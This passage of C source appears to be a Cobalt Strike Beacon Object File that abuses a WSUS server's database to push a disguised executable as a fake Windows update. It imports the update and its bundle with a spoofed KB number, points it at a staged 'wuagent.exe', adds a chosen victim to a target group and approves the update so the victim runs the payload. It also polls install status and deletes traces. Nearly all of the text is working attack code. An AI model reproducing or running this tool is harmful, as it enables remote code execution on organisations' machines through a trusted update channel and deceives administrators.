    sb_puts(&q, "declare @iImported int\ndeclare @iLocalRevisionID int\nexec spImportUpdate @UpdateXml=N'\n");
    sb_puts(&q, "<upd:Update xmlns:b=\"http://schemas.microsoft.com/msus/2002/12/LogicalApplicabilityRules\" xmlns:pub=\"http://schemas.microsoft.com/msus/2002/12/Publishing\" xmlns:cbs=\"http://schemas.microsoft.com/msus/2002/12/UpdateHandlers/Cbs\" xmlns:cbsar=\"http://schemas.microsoft.com/msus/2002/12/CbsApplicabilityRules\" xmlns:upd=\"http://schemas.microsoft.com/msus/2002/12/Update\">\n");
    sb_puts(&q, "\t<upd:UpdateIdentity UpdateID=\""); sb_puts(&q, gupd); sb_puts(&q, "\" RevisionNumber=\"202\" />\n");
    sb_puts(&q, "\t<upd:Properties DefaultPropertiesLanguage=\"en\" UpdateType=\"Software\" Handler=\"http://schemas.microsoft.com/msus/2002/12/UpdateHandlers/Cbs\" MaxDownloadSize=\"");
    sb_putd(&q, size); sb_puts(&q, "\" MinDownloadSize=\""); sb_putd(&q, size);
    sb_puts(&q, "\" PublicationState=\"Published\" CreationDate=\""); sb_puts(&q, dstr);
    sb_puts(&q, "T00:03:55.912Z\" PublisherID=\"" PUBLISHER_GUID "\">\n");
    sb_puts(&q, "\t\t<upd:InstallationBehavior RebootBehavior=\"CanRequestReboot\" />\n");
    sb_puts(&q, "\t\t<upd:UninstallationBehavior RebootBehavior=\"CanRequestReboot\" />\n");
    sb_puts(&q, "\t</upd:Properties>\n");
    sb_puts(&q, "\t<upd:LocalizedPropertiesCollection>\n\t\t<upd:LocalizedProperties>\n");
    sb_puts(&q, "\t\t\t<upd:Language>en</upd:Language>\n\t\t\t<upd:Title>Windows-Update</upd:Title>\n");
    sb_puts(&q, "\t\t</upd:LocalizedProperties>\n\t</upd:LocalizedPropertiesCollection>\n");
    sb_puts(&q, "\t<upd:ApplicabilityRules>\n");
    sb_puts(&q, "\t\t<upd:IsInstalled><b:False /></upd:IsInstalled>\n");
    sb_puts(&q, "\t\t<upd:IsInstallable><b:True /></upd:IsInstallable>\n");
    sb_puts(&q, "\t</upd:ApplicabilityRules>\n");
    sb_puts(&q, "\t<upd:Files>\n");
    sb_puts(&q, "\t\t<upd:File Digest=\""); sb_puts(&q, sha1b64);
    sb_puts(&q, "\" DigestAlgorithm=\"SHA1\" FileName=\"wuagent.exe\" Size=\""); sb_putd(&q, size);
    sb_puts(&q, "\" Modified=\""); sb_puts(&q, dstr); sb_puts(&q, "T15:26:20.723\">\n");
    sb_puts(&q, "\t\t\t<upd:AdditionalDigest Algorithm=\"SHA256\">"); sb_puts(&q, sha256b64);
    sb_puts(&q, "</upd:AdditionalDigest>\n");
    sb_puts(&q, "\t\t</upd:File>\n\t</upd:Files>\n");
    sb_puts(&q, "\t<upd:HandlerSpecificData xsi:type=\"cmd: CommandLineInstallation\" xmlns:xsi=\"http://www.w3.org/2001/XMLSchema-instance\" xmlns:pub=\"http://schemas.microsoft.com/msus/2002/12/Publishing\">\n");
    sb_puts(&q, "\t\t<cmd:InstallCommand Arguments=\""); sb_put_html2(&q, pargs);
    sb_puts(&q, "\" Program=\"wuagent.exe\" RebootByDefault=\"false\" DefaultResult=\"Succeeded\" xmlns:cmd=\"http://schemas.microsoft.com/msus/2002/12/UpdateHandlers/CommandLineInstallation\">\n");
    sb_puts(&q, "\t\t\t<cmd:ReturnCode Reboot=\"false\" Result=\"Succeeded\" Code=\"0\" />\n");
    sb_puts(&q, "\t\t</cmd:InstallCommand>\n");
    sb_puts(&q, "\t</upd:HandlerSpecificData>\n");
    sb_puts(&q, "</upd:Update>',");
    sb_puts(&q, "@UpstreamServerLocalID=1,@Imported=@iImported output,@localRevisionID=@iLocalRevisionID output,@UpdateXmlCompressed=NULL\n");
    sb_puts(&q, "select @iImported,@iLocalRevisionID");
    if (q.oom) { BeaconPrintf(CALLBACK_ERROR, "[!] oom"); goto fail; }
    if (!sql_ok(c, q.p, &r)) { sb_free(&q); goto fail; }
    revInner = r && r->cells[1] ? xatol(r->cells[1]) : 0;
    if (r) tds_result_free(r);
    r = NULL;
    if (revInner == 0) {
        BeaconPrintf(CALLBACK_ERROR, "[!] spImportUpdate returned revisionID 0 — update import failed");
        goto fail;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[+] inner update imported (UpdateID %s, revision %ld)", gupd, revInner);
    sb_free(&q);

    /* ---- 2. client-sync fragments for the inner update ---- */
    sb_puts(&q, "exec spSaveXmlFragment '"); sb_puts(&q, gupd);
    sb_puts(&q, "',202,1,N'&lt;UpdateIdentity UpdateID=\""); sb_puts(&q, gupd);
    sb_puts(&q, "\" RevisionNumber=\"202\" /&gt;&lt;Properties UpdateType=\"Software\" /&gt;&lt;Relationships&gt;&lt;/Relationships&gt;&lt;ApplicabilityRules&gt;&lt;IsInstalled&gt;&lt;False /&gt;&lt;/IsInstalled&gt;&lt;IsInstallable&gt;&lt;True /&gt;&lt;/IsInstallable&gt;&lt;/ApplicabilityRules&gt;',NULL");
    if (q.oom) { BeaconPrintf(CALLBACK_ERROR, "[!] oom"); goto fail; }
    if (!sql_ok(c, q.p, NULL)) goto fail;
    sb_free(&q);

    sb_puts(&q, "exec spSaveXmlFragment '"); sb_puts(&q, gupd);
    sb_puts(&q, "',202,4,N'&lt;LocalizedProperties&gt;&lt;Language&gt;en&lt;/Language&gt;&lt;Title&gt;Windows-Update&lt;/Title&gt;&lt;/LocalizedProperties&gt;',NULL,'en'");
    if (q.oom) { BeaconPrintf(CALLBACK_ERROR, "[!] oom"); goto fail; }
    if (!sql_ok(c, q.p, NULL)) goto fail;
    sb_free(&q);

    sb_puts(&q, "exec spSaveXmlFragment '"); sb_puts(&q, gupd);
    sb_puts(&q, "',202,2,N'&lt;ExtendedProperties DefaultPropertiesLanguage=\"en\" Handler=\"http://schemas.microsoft.com/msus/2002/12/UpdateHandlers/CommandLineInstallation\" MaxDownloadSize=\"");
    sb_putd(&q, size);
    sb_puts(&q, "\" MinDownloadSize=\""); sb_putd(&q, size);
    sb_puts(&q, "\"&gt;&lt;InstallationBehavior RebootBehavior=\"NeverReboots\" /&gt;&lt;/ExtendedProperties&gt;&lt;Files&gt;&lt;File Digest=\"");
    sb_puts(&q, sha1b64);
    sb_puts(&q, "\" DigestAlgorithm=\"SHA1\" FileName=\"wuagent.exe\" Size=\""); sb_putd(&q, size);
    sb_puts(&q, "\" Modified=\""); sb_puts(&q, dstr);
    sb_puts(&q, "T15:26:20.723\"&gt;&lt;AdditionalDigest Algorithm=\"SHA256\"&gt;"); sb_puts(&q, sha256b64);
    sb_puts(&q, "&lt;/AdditionalDigest&gt;&lt;/File&gt;&lt;/Files&gt;&lt;HandlerSpecificData type=\"cmd:CommandLineInstallation\"&gt;&lt;InstallCommand Arguments=\"");
    sb_put_html2(&q, pargs);
    sb_puts(&q, "\" Program=\"wuagent.exe\" RebootByDefault=\"false\" DefaultResult=\"Succeeded\"&gt;&lt;ReturnCode Reboot=\"false\" Result=\"Succeeded\" Code=\"-1\" /&gt;&lt;/InstallCommand&gt;&lt;/HandlerSpecificData&gt;',NULL");
    if (q.oom) { BeaconPrintf(CALLBACK_ERROR, "[!] oom"); goto fail; }
    if (!sql_ok(c, q.p, NULL)) goto fail;
    sb_free(&q);

    /* ---- 3. content URL for the staged file ---- */
    sb_puts(&q, "exec spSetBatchURL @urlBatch=N'<ROOT><item FileDigest=\""); sb_puts(&q, sha1b64);
    sb_puts(&q, "\" MUURL=\""); sb_puts(&q, ssl ? "https://" : "http://"); sb_puts(&q, fqdn);
    sb_putc(&q, ':'); sb_putd(&q, port);
    sb_puts(&q, "/Content/wuagent.exe\" USSURL=\"\" /></ROOT>'");
    if (q.oom) { BeaconPrintf(CALLBACK_ERROR, "[!] oom"); goto fail; }
    if (!sql_ok(c, q.p, NULL)) goto fail;
    sb_free(&q);

    /* ---- 4. deployment automation for the inner revision ---- */
    sb_puts(&q, "exec spDeploymentAutomation @revisionID = "); sb_putd(&q, (unsigned long long)revInner);
    if (q.oom) { BeaconPrintf(CALLBACK_ERROR, "[!] oom"); goto fail; }
    if (!sql_ok(c, q.p, NULL)) goto fail;
    sb_free(&q);

    /* ---- 5. import the bundle (rev 204) ---- */
    sb_puts(&q, "declare @iImported int\ndeclare @iLocalRevisionID int\nexec spImportUpdate @UpdateXml=N'\n");
    sb_puts(&q, "<upd:Update xmlns:pub=\"http://schemas.microsoft.com/msus/2002/12/Publishing\" xmlns:upd=\"http://schemas.microsoft.com/msus/2002/12/Update\">\n");
    sb_puts(&q, "\t<upd:UpdateIdentity UpdateID=\""); sb_puts(&q, gbun); sb_puts(&q, "\" RevisionNumber=\"204\" />\n");
    sb_puts(&q, "\t<upd:Properties DefaultPropertiesLanguage=\"en\" UpdateType=\"Software\" ExplicitlyDeployable=\"true\" AutoSelectOnWebSites=\"true\" MsrcSeverity=\"Important\" IsPublic=\"false\" IsBeta=\"false\" PublicationState=\"Published\" CreationDate=\"");
    sb_puts(&q, dstr); sb_puts(&q, "\" PublisherID=\"" PUBLISHER_GUID "\" LegacyName=\"");
    sb_put_sql(&q, title);
    sb_puts(&q, "\">\n");
    sb_puts(&q, "\t\t<upd:SupportUrl>https://support.microsoft.com</upd:SupportUrl>\n");
    sb_puts(&q, "\t\t<upd:KBArticleID>"); sb_put_sql(&q, kb); sb_puts(&q, "</upd:KBArticleID>\n");
    sb_puts(&q, "\t</upd:Properties>\n");
    sb_puts(&q, "\t<upd:LocalizedPropertiesCollection>\n\t\t<upd:LocalizedProperties>\n");
    sb_puts(&q, "\t\t\t<upd:Language>en</upd:Language>\n\t\t\t<upd:Title>"); sb_put_sql(&q, title);
    sb_puts(&q, "</upd:Title>\n");
    sb_puts(&q, "\t\t\t<upd:Description>Install this update to resolve issues in Windows.</upd:Description>\n");
    sb_puts(&q, "\t\t</upd:LocalizedProperties>\n\t</upd:LocalizedPropertiesCollection>\n");
    sb_puts(&q, "\t<upd:Relationships>\n");
    sb_puts(&q, "\t\t<upd:Prerequisites>\n\t\t\t<upd:AtLeastOne IsCategory=\"true\">\n");
    sb_puts(&q, "\t\t\t\t<upd:UpdateIdentity UpdateID=\"" WIN_CATEGORY_GUID "\" />\n");
    sb_puts(&q, "\t\t\t</upd:AtLeastOne>\n\t\t</upd:Prerequisites>\n");
    sb_puts(&q, "\t\t<upd:BundledUpdates>\n\t\t\t<upd:UpdateIdentity UpdateID=\""); sb_puts(&q, gupd);
    sb_puts(&q, "\" RevisionNumber=\"202\" />\n\t\t</upd:BundledUpdates>\n");
    sb_puts(&q, "\t</upd:Relationships>\n");
    sb_puts(&q, "</upd:Update>',");
    sb_puts(&q, "@UpstreamServerLocalID=1,@Imported=@iImported output,@localRevisionID=@iLocalRevisionID output,@UpdateXmlCompressed=NULL\n");
    sb_puts(&q, "select @iImported,@iLocalRevisionID");
    if (q.oom) { BeaconPrintf(CALLBACK_ERROR, "[!] oom"); goto fail; }
    if (!sql_ok(c, q.p, &r)) goto fail;
    revBundle = r && r->cells[1] ? xatol(r->cells[1]) : 0;
    if (r) tds_result_free(r);
    r = NULL;
    if (revBundle == 0) {
        BeaconPrintf(CALLBACK_ERROR, "[!] spImportUpdate returned revisionID 0 — bundle import failed");
        goto fail;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[+] bundle imported (UpdateID %s, revision %ld)", gbun, revBundle);
    sb_free(&q);

    /* ---- 6. client-sync fragments for the bundle ---- */
    sb_puts(&q, "exec spSaveXmlFragment '"); sb_puts(&q, gbun);
    sb_puts(&q, "',204,1,N'&lt;UpdateIdentity UpdateID=\""); sb_puts(&q, gbun);
    sb_puts(&q, "\" RevisionNumber=\"204\" /&gt;&lt;Properties UpdateType=\"Software\" ExplicitlyDeployable=\"true\" AutoSelectOnWebSites=\"true\" /&gt;&lt;Relationships&gt;&lt;Prerequisites&gt;&lt;AtLeastOne IsCategory=\"true\"&gt;&lt;UpdateIdentity UpdateID=\"" WIN_CATEGORY_GUID "\" /&gt;&lt;/AtLeastOne&gt;&lt;/Prerequisites&gt;&lt;BundledUpdates&gt;&lt;UpdateIdentity UpdateID=\"");
    sb_puts(&q, gupd);
    sb_puts(&q, "\" RevisionNumber=\"202\" /&gt;&lt;/BundledUpdates&gt;&lt;/Relationships&gt;',NULL");
    if (q.oom) { BeaconPrintf(CALLBACK_ERROR, "[!] oom"); goto fail; }
    if (!sql_ok(c, q.p, NULL)) goto fail;
    sb_free(&q);

    sb_puts(&q, "exec spSaveXmlFragment '"); sb_puts(&q, gbun);
    sb_puts(&q, "',204,4,N'&lt;LocalizedProperties&gt;&lt;Language&gt;en&lt;/Language&gt;&lt;Title&gt;");
    sb_put_html1(&q, title);
    sb_puts(&q, "&lt;/Title&gt;&lt;Description&gt;Install this update to resolve issues in Windows.&lt;/Description&gt;&lt;/LocalizedProperties&gt;', NULL, 'en'");
    if (q.oom) { BeaconPrintf(CALLBACK_ERROR, "[!] oom"); goto fail; }
    if (!sql_ok(c, q.p, NULL)) goto fail;
    sb_free(&q);

    sb_puts(&q, "exec spSaveXmlFragment '"); sb_puts(&q, gbun);
    sb_puts(&q, "',204,2,N'&lt;ExtendedProperties DefaultPropertiesLanguage=\"en\" MsrcSeverity=\"Important\" IsBeta=\"false\"&gt;&lt;SupportUrl&gt;https://support.microsoft.com&lt;/SupportUrl&gt;&lt;KBArticleID&gt;");
    sb_put_html1(&q, kb);
    sb_puts(&q, "&lt;/KBArticleID&gt;&lt;/ExtendedProperties&gt;',NULL");
    if (q.oom) { BeaconPrintf(CALLBACK_ERROR, "[!] oom"); goto fail; }
    if (!sql_ok(c, q.p, NULL)) goto fail;
    sb_free(&q);

    /* ---- 7. deployment automation for the bundle revision ---- */
    sb_puts(&q, "exec spDeploymentAutomation @revisionID = "); sb_putd(&q, (unsigned long long)revBundle);
    if (q.oom) { BeaconPrintf(CALLBACK_ERROR, "[!] oom"); goto fail; }
    if (!sql_ok(c, q.p, NULL)) goto fail;
    sb_free(&q);

    BeaconPrintf(CALLBACK_OUTPUT, "[+] update created. Bundle UpdateID: %s", gbun);
    BeaconPrintf(CALLBACK_OUTPUT, "[i] next: wsusbof_approve %s <victim-fqdn>", gbun);
    BeaconPrintf(CALLBACK_OUTPUT, "[i] poll: wsusbof_check %s -computer <victim-fqdn>", gbun);
    BeaconPrintf(CALLBACK_OUTPUT, "[i] cleanup: wsusbof_delete %s -computer <victim-fqdn>", gbun);

fail:
    sb_free(&q); sb_free(&dst);
    if (contentdir) HFREE(contentdir);
    if (r) tds_result_free(r);
    if (c) tds_close(c);
}

/* resolve a victim: SUSDB ComputerID (guid) + TargetID (int) */
static int get_target_ids(tds_conn *c, const char *computer, char *compid, size_t compid_cap, long *targetid)
{
    sbuf q = {0};
    tds_result *r = NULL;
    int i;

    sb_puts(&q, "exec spGetComputerTargetByName @fullDomainName = N'");
    sb_put_sql(&q, computer);
    sb_puts(&q, "'");
    if (q.oom) { sb_free(&q); return 0; }
    if (!sql_ok(c, q.p, &r)) { sb_free(&q); if (r) tds_result_free(r); return 0; }
    sb_free(&q);

    compid[0] = 0;
    if (r) {
        for (i = 0; i < 32; i++)
            if (r->cells[i] && looks_like_guid(r->cells[i])) {
                xmemcpy(compid, r->cells[i], 37);
                break;
            }
        tds_result_free(r);
    }
    if (!compid[0]) {
        BeaconPrintf(CALLBACK_ERROR, "[!] target computer not found in SUSDB: %s", computer);
        return 0;
    }

    sb_puts(&q, "SELECT dbo.fnGetComputerTargetID('"); sb_puts(&q, compid); sb_puts(&q, "')");
    if (q.oom) { sb_free(&q); return 0; }
    if (!sql_ok(c, q.p, &r)) { sb_free(&q); if (r) tds_result_free(r); return 0; }
    sb_free(&q);
    *targetid = 0;
    if (r) {
        if (r->cells[0]) *targetid = xatol(r->cells[0]);
        tds_result_free(r);
    }
    if (*targetid == 0) {
        BeaconPrintf(CALLBACK_ERROR, "[!] fnGetComputerTargetID returned nothing for %s", computer);
        return 0;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[+] target %s = ComputerID %s, TargetID %ld", computer, compid, *targetid);
    return 1;
}

/* look up a target group by name; if absent, create it. On success groupid
 * holds the group's GUID string. */
static int get_or_create_group(tds_conn *c, const char *groupname, char *groupid, int create_if_missing)
{
    sbuf q = {0};
    tds_result *r = NULL;

    sb_puts(&q, "SELECT TargetGroupID FROM dbo.tbTargetGroup WHERE Name = N'");
    sb_put_sql(&q, groupname);
    sb_puts(&q, "'");
    if (q.oom) { sb_free(&q); return 0; }
    if (!sql_ok(c, q.p, &r)) { sb_free(&q); if (r) tds_result_free(r); return 0; }
    sb_free(&q);

    if (r) {
        int found = r->cells[0] && looks_like_guid(r->cells[0]);
        if (found) xmemcpy(groupid, r->cells[0], 37);
        tds_result_free(r);
        if (found) {
            BeaconPrintf(CALLBACK_OUTPUT, "[+] group exists: %s (%s)", groupname, groupid);
            return 1;
        }
    }

    if (!create_if_missing) return 0;

    {
        GUID g;
        char gstr[40];
        if (RPCRT4$UuidCreate(&g) != 0) return 0;
        guid_str(&g, gstr);

        sb_puts(&q, "exec spCreateTargetGroup @name=N'");
        sb_put_sql(&q, groupname);
        sb_puts(&q, "', @id='"); sb_puts(&q, gstr); sb_puts(&q, "'");
        if (q.oom) { sb_free(&q); return 0; }
        if (!sql_ok(c, q.p, NULL)) { sb_free(&q); return 0; }
        sb_free(&q);
        xmemcpy(groupid, gstr, 37);
        BeaconPrintf(CALLBACK_OUTPUT, "[+] group created: %s (%s)", groupname, groupid);
    }
    return 1;
}

/* ---------------- approve ---------------- */
static void action_approve(datap *parser)
{
    char *pipe    = BeaconDataExtract(parser, NULL);
    char *db      = BeaconDataExtract(parser, NULL);
    char *updateid = BeaconDataExtract(parser, NULL);
    char *computer = BeaconDataExtract(parser, NULL);
    char *groupname = BeaconDataExtract(parser, NULL);
    char *approver  = BeaconDataExtract(parser, NULL);

    char compid[64], groupid[40];
    long targetid = 0;
    tds_conn *c = NULL;
    sbuf q = {0};

    if (!updateid || !*updateid || !computer || !*computer) {
        BeaconPrintf(CALLBACK_ERROR, "[!] usage: wsusbof approve [pipe] [db] <updateid> <computer> [groupname] [approver]");
        return;
    }
    if (!groupname || !*groupname) groupname = "InjectGroup";
    if (!approver || !*approver)    approver = "WUS Server";

    BeaconPrintf(CALLBACK_OUTPUT, "[*] wsusbof approve: update=%s target=%s group=%s",
                 updateid, computer, groupname);

    if (!tds_default_connect(pipe, db, &c)) return;

    if (!get_target_ids(c, computer, compid, sizeof(compid), &targetid)) goto out;
    if (!get_or_create_group(c, groupname, groupid, 1)) goto out;

    /* already a member? spAddTargetToTargetGroup raises on duplicates */
    {
        tds_result *r = NULL;
        sb_puts(&q, "SELECT COUNT(*) FROM dbo.tbTargetInTargetGroup WHERE TargetGroupID='");
        sb_puts(&q, groupid);
        sb_puts(&q, "' AND TargetID=");
        sb_putd(&q, (unsigned long long)targetid);
        if (q.oom) { BeaconPrintf(CALLBACK_ERROR, "[!] oom"); goto out; }
        if (!sql_ok(c, q.p, &r)) goto out;
        sb_free(&q);
        if (r && r->cells[0] && xatol(r->cells[0]) > 0) {
            BeaconPrintf(CALLBACK_OUTPUT, "[+] %s already in group %s", computer, groupname);
            if (r) tds_result_free(r);
            r = NULL;
            goto deploy;
        }
        if (r) tds_result_free(r);
    }

    sb_puts(&q, "exec spAddTargetToTargetGroup @targetGroupID='"); sb_puts(&q, groupid);
    sb_puts(&q, "', @targetID="); sb_putd(&q, (unsigned long long)targetid);
    if (q.oom) { BeaconPrintf(CALLBACK_ERROR, "[!] oom"); goto out; }
    if (!sql_ok(c, q.p, NULL)) goto out;
    sb_free(&q);
    BeaconPrintf(CALLBACK_OUTPUT, "[+] %s added to group %s", computer, groupname);

deploy:

    sb_puts(&q, "exec spDeployUpdate @updateID='"); sb_put_sql(&q, updateid);
    sb_puts(&q, "',@revisionNumber=204,@actionID=0,@targetGroupID='"); sb_puts(&q, groupid);
    sb_puts(&q, "',@adminName=N'"); sb_put_sql(&q, approver);
    sb_puts(&q, "',@isAssigned=1,@downloadPriority=1,@failIfReplica=0,@isReplica=0");
    if (q.oom) { BeaconPrintf(CALLBACK_ERROR, "[!] oom"); goto out; }
    if (!sql_ok(c, q.p, NULL)) goto out;
    sb_free(&q);
    BeaconPrintf(CALLBACK_OUTPUT, "[+] update approved for group %s — victim executes on next WU checkin", groupname);
    BeaconPrintf(CALLBACK_OUTPUT, "[i] poll with: wsusbof check [pipe] [db] %s %s", updateid, computer);

out:
    sb_free(&q);
    if (c) tds_close(c);
}

/* ---------------- check ---------------- */
static void action_check(datap *parser)
{
    char *pipe     = BeaconDataExtract(parser, NULL);
    char *db       = BeaconDataExtract(parser, NULL);
    char *updateid = BeaconDataExtract(parser, NULL);
    char *computer = BeaconDataExtract(parser, NULL);

    char compid[64];
    long targetid = 0, localupdateid = 0, state = 0;
    tds_conn *c = NULL;
    tds_result *r = NULL;
    sbuf q = {0};

    if (!updateid || !*updateid) {
        BeaconPrintf(CALLBACK_ERROR, "[!] usage: wsusbof check [pipe] [db] <updateid> [computer]");
        return;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "[*] wsusbof check: update=%s target=%s",
                 updateid, (computer && *computer) ? computer : "(any)");

    if (!tds_default_connect(pipe, db, &c)) return;

    sb_puts(&q, "SELECT LocalUpdateID FROM dbo.tbUpdate WHERE UpdateID = '");
    sb_put_sql(&q, updateid);
    sb_puts(&q, "'");
    if (q.oom) { BeaconPrintf(CALLBACK_ERROR, "[!] oom"); goto out; }
    if (!sql_ok(c, q.p, &r)) goto out;
    sb_free(&q);
    if (r) {
        if (r->cells[0]) localupdateid = xatol(r->cells[0]);
        tds_result_free(r);
        r = NULL;
    }
    if (localupdateid == 0) {
        BeaconPrintf(CALLBACK_ERROR, "[!] UpdateID %s not found in SUSDB", updateid);
        goto out;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[+] update found (LocalUpdateID %ld)", localupdateid);

    if (!computer || !*computer)
        goto out;

    if (!get_target_ids(c, computer, compid, sizeof(compid), &targetid)) goto out;

    sb_puts(&q, "SELECT SummarizationState FROM dbo.tbUpdateStatusPerComputer WHERE LocalUpdateID=");
    sb_putd(&q, (unsigned long long)localupdateid);
    sb_puts(&q, " AND TargetID=");
    sb_putd(&q, (unsigned long long)targetid);
    if (q.oom) { BeaconPrintf(CALLBACK_ERROR, "[!] oom"); goto out; }
    if (!sql_ok(c, q.p, &r)) goto out;
    sb_free(&q);
    if (r) {
        if (r->cells[0]) state = xatol(r->cells[0]);
        tds_result_free(r);
        r = NULL;
    }
    switch (state) {
    case 0:  BeaconPrintf(CALLBACK_OUTPUT, "[*] no status row yet — client has not checked in since approval"); break;
    case 1:  BeaconPrintf(CALLBACK_OUTPUT, "[*] update is not needed"); break;
    case 2:  BeaconPrintf(CALLBACK_OUTPUT, "[*] update is not installed (needed)"); break;
    case 3:  BeaconPrintf(CALLBACK_OUTPUT, "[*] update is downloaded"); break;
    case 4:  BeaconPrintf(CALLBACK_OUTPUT, "[+] update is INSTALLED"); break;
    case 5:  BeaconPrintf(CALLBACK_ERROR, "[!] update FAILED"); break;
    case 6:  BeaconPrintf(CALLBACK_OUTPUT, "[*] reboot required"); break;
    default: BeaconPrintf(CALLBACK_OUTPUT, "[*] unknown SummarizationState %ld", state); break;
    }

out:
    sb_free(&q);
    if (r) tds_result_free(r);
    if (c) tds_close(c);
}

/* ---------------- delete ---------------- */
static void action_delete(datap *parser)
{
    char *pipe     = BeaconDataExtract(parser, NULL);
    char *db       = BeaconDataExtract(parser, NULL);
    char *updateid = BeaconDataExtract(parser, NULL);
    char *computer = BeaconDataExtract(parser, NULL);
    char *groupname = BeaconDataExtract(parser, NULL);
    char *keepflag  = BeaconDataExtract(parser, NULL);

    char compid[64], groupid[40];
    long targetid = 0;
    int keepgroup;
    char *contentdir = NULL;
    tds_conn *c = NULL;
    sbuf q = {0}, dst = {0};

    if (!updateid || !*updateid) {
        BeaconPrintf(CALLBACK_ERROR, "[!] usage: wsusbof delete [pipe] [db] <updateid> [computer] [groupname] [keepgroup 0|1]");
        return;
    }
    if (!groupname || !*groupname) groupname = "InjectGroup";
    keepgroup = (keepflag && keepflag[0] == '1');

    BeaconPrintf(CALLBACK_OUTPUT, "[*] wsusbof delete: update=%s target=%s group=%s keepgroup=%d",
                 updateid, (computer && *computer) ? computer : "(none)", groupname, keepgroup);

    if (!tds_default_connect(pipe, db, &c)) return;

    sb_puts(&q, "exec spDeclineUpdate @updateID='"); sb_put_sql(&q, updateid); sb_puts(&q, "'");
    if (q.oom) { BeaconPrintf(CALLBACK_ERROR, "[!] oom"); goto out; }
    if (!sql_ok(c, q.p, NULL)) goto out;
    sb_free(&q);
    BeaconPrintf(CALLBACK_OUTPUT, "[+] update declined");

    sb_puts(&q, "exec spDeleteUpdateByUpdateID @updateID='"); sb_put_sql(&q, updateid); sb_puts(&q, "'");
    if (q.oom) { BeaconPrintf(CALLBACK_ERROR, "[!] oom"); goto out; }
    if (!sql_ok(c, q.p, NULL)) goto out;
    sb_free(&q);
    BeaconPrintf(CALLBACK_OUTPUT, "[+] update deleted");

    if (computer && *computer) {
        if (!get_target_ids(c, computer, compid, sizeof(compid), &targetid)) goto out;
        if (get_or_create_group(c, groupname, groupid, 0)) {
            /* member? if not, skip removal — spRemoveTargetFromTargetGroup raises */
            tds_result *r = NULL;
            int member = 0;
            sb_puts(&q, "SELECT COUNT(*) FROM dbo.tbTargetInTargetGroup WHERE TargetGroupID='");
            sb_puts(&q, groupid);
            sb_puts(&q, "' AND TargetID=");
            sb_putd(&q, (unsigned long long)targetid);
            if (q.oom) { BeaconPrintf(CALLBACK_ERROR, "[!] oom"); goto out; }
            if (!sql_ok(c, q.p, &r)) goto out;
            sb_free(&q);
            if (r && r->cells[0] && xatol(r->cells[0]) > 0) member = 1;
            if (r) tds_result_free(r);

            if (member) {
                sb_puts(&q, "exec spRemoveTargetFromTargetGroup @targetGroupID='"); sb_puts(&q, groupid);
                sb_puts(&q, "', @targetID="); sb_putd(&q, (unsigned long long)targetid);
                if (q.oom) { BeaconPrintf(CALLBACK_ERROR, "[!] oom"); goto out; }
                if (!sql_ok(c, q.p, NULL)) goto out;
                sb_free(&q);
                BeaconPrintf(CALLBACK_OUTPUT, "[+] %s removed from group %s", computer, groupname);
            } else {
                BeaconPrintf(CALLBACK_OUTPUT, "[i] %s not in group %s — nothing to remove", computer, groupname);
            }

            if (!keepgroup) {
                sb_puts(&q, "exec spDeleteTargetGroup @targetGroupID='"); sb_puts(&q, groupid); sb_puts(&q, "'");
                if (q.oom) { BeaconPrintf(CALLBACK_ERROR, "[!] oom"); goto out; }
                if (!sql_ok(c, q.p, NULL)) goto out;
                sb_free(&q);
                BeaconPrintf(CALLBACK_OUTPUT, "[+] group %s deleted", groupname);
            }
        } else {
            BeaconPrintf(CALLBACK_OUTPUT, "[i] group %s not found — skipping group cleanup", groupname);
        }
    }

    /* staged content file (best effort — same path create used) */
    contentdir = reg_read_str(WSUS_REGSETUP, "ContentDir");
    if (contentdir && *contentdir) {
        sb_puts(&dst, contentdir);
        if (dst.p && dst.p[dst.len - 1] == '\\') dst.len--;
        sb_puts(&dst, "\\WsusContent\\wuagent.exe");
        if (dst.p && KERNEL32$DeleteFileA(dst.p))
            BeaconPrintf(CALLBACK_OUTPUT, "[+] staged payload removed: %s", dst.p);
        else
            BeaconPrintf(CALLBACK_OUTPUT, "[i] staged payload not removed (absent or locked): %s",
                         dst.p ? dst.p : "(oom)");
    }
    if (contentdir) HFREE(contentdir);
    BeaconPrintf(CALLBACK_OUTPUT, "[+] delete complete");

out:
    sb_free(&q); sb_free(&dst);
    if (contentdir) HFREE(contentdir);
    if (c) tds_close(c);
}

/* ---------------- entrypoint ---------------- */
void go(char *args, int alen)
{
    datap parser;
    char *action = NULL;

    if (alen <= 0 || !args) {
        usage();
        return;
    }

    parser.original = NULL;
    parser.buffer = args;
    parser.length = alen;
    parser.size = alen;

    /* NOTE: initialize via BeaconDataParse (beacon.h) in the real loader path;
     * manual init above keeps the struct off .bss in case a loader skips parse. */
    BeaconDataParse(&parser, args, alen);

    action = BeaconDataExtract(&parser, NULL);
    if (!action || !*action) {
        usage();
        return;
    }

    if (xstreq(action, "locate")) {
        action_locate();
    } else if (xstreq(action, "test")) {
        action_test(&parser);
    } else if (xstreq(action, "query")) {
        action_query(&parser);
    } else if (xstreq(action, "create")) {
        action_create(&parser);
    } else if (xstreq(action, "approve")) {
        action_approve(&parser);
    } else if (xstreq(action, "check")) {
        action_check(&parser);
    } else if (xstreq(action, "delete")) {
        action_delete(&parser);
    } else {
        BeaconPrintf(CALLBACK_ERROR, "[!] unknown action: %s", action);
        usage();
    }
}
